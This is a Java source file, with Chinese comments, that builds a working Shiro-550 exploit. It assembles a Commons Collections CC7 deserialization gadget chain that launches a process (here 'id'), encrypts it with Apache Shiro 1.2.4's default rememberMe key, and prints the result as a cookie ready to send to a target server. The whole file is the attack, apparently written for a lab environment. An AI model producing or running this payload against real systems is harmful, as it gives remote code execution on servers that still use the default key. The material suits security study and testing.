import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;
import org.apache.shiro.codec.Base64;
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;

public class Shiro550AttackBuilder {
    public static void main(String[] args) throws Exception {
        // 1. 先定义 ChainedTransformer 最终要执行的五个 Transformer。
        Transformer[] realTransformers = new Transformer[]{
                // 第一步：提供 ProcessBuilder.class 作为后续反射调用的起点。
                new ConstantTransformer(ProcessBuilder.class),
                // 第二步：反射调用 ProcessBuilder.class.getConstructor(String[].class)，获取构造方法。
                new InvokerTransformer(
                        "getConstructor",
                        new Class[]{Class[].class},
                        new Object[]{new Class[]{String[].class}}
                ),
                // 第三步：反射调用 Constructor.newInstance()，创建 ProcessBuilder("id")。
                new InvokerTransformer(
                        "newInstance",
                        new Class[]{Object[].class},
                        new Object[]{new Object[]{new String[]{"id"}}}
                ),
                // 第四步：调用 inheritIO()，让 id 命令输出显示在漏洞环境终端。
                new InvokerTransformer("inheritIO", new Class[0], new Object[0]),
                // 第五步：调用 start()，真正启动进程执行命令。
                new InvokerTransformer("start", new Class[0], new Object[0])
        };

        // 2. 构造 CC7 触发对象图之前，先把 ChainedTransformer 设置成无害链。
        // 原因是下面调用 Hashtable.put() 构造对象图时，就会发生 key 的 hash / equals 比较。如果此时已经放入 realTransformers，命令会在攻击者本机构造 payload 时提前执行。
        ChainedTransformer chain = new ChainedTransformer(new Transformer[]{
                // 构造 Hashtable 时会发生一次 key 比较。这里返回 2，避免两个 LazyMap 在构造阶段被判断为相等并合并。
                new ConstantTransformer(2)
        });

        // 3. 构造 CC7 的核心对象图：两个 LazyMap 作为 Hashtable 的 key。
        Map innerMap1 = new HashMap();
        Map innerMap2 = new HashMap();
        Map lazyMap1 = LazyMap.decorate(innerMap1, chain);
        Map lazyMap2 = LazyMap.decorate(innerMap2, chain);

        // "yy" 和 "zZ" 的 hashCode 相同，用于让 Hashtable 反序列化时进入 key equals 比较。
        lazyMap1.put("yy", 1);
        lazyMap2.put("zZ", 1);

        Hashtable table = new Hashtable();
        table.put(lazyMap1, 1);
        table.put(lazyMap2, 2);

        // Hashtable.put(lazyMap2, 2) 过程中可能已经让 LazyMap 生成对方的 key。
        // 两个方向都删除一次，保证不同 JDK 的 Hashtable 比较顺序下，反序列化时仍会触发 LazyMap.get()。
        lazyMap1.remove("zZ");
        lazyMap2.remove("yy");

        // 4. CC7 对象图准备好后，再把无害 Transformer 数组替换成真实命令链。
        // 这样触发点仍然在 Hashtable / LazyMap，真正执行动作发生在 ChainedTransformer.transform()。
        Field transformersField = ChainedTransformer.class.getDeclaredField("iTransformers");
        transformersField.setAccessible(true);
        transformersField.set(chain, realTransformers);

        // 5. 序列化 CC7 对象图。
        // Shiro 解密 rememberMe 后，最终会把这段字节交给 ObjectInputStream.readObject()。
        ByteArrayOutputStream serializedBytes = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(serializedBytes)) {
            out.writeObject(table);
        }

        // 6. 使用 Shiro 1.2.4 默认 rememberMe 密钥加密 payload。
        // 这一步只是把 CC7 序列化数据包装成 Shiro 能识别的 rememberMe Cookie。
        byte[] key = Base64.decode("kPH+bIxk5D2deZiIxcaaaA==");
        AesCipherService cipherService = new AesCipherService();
        ByteSource encrypted = cipherService.encrypt(serializedBytes.toByteArray(), key);
        String rememberMe = Base64.encodeToString(encrypted.getBytes());

        // 只输出 Cookie 值，方便终端用 COOKIE=$(java ...) 接住后直接发送 HTTP 请求。
        System.out.println(rememberMe);
    }
}
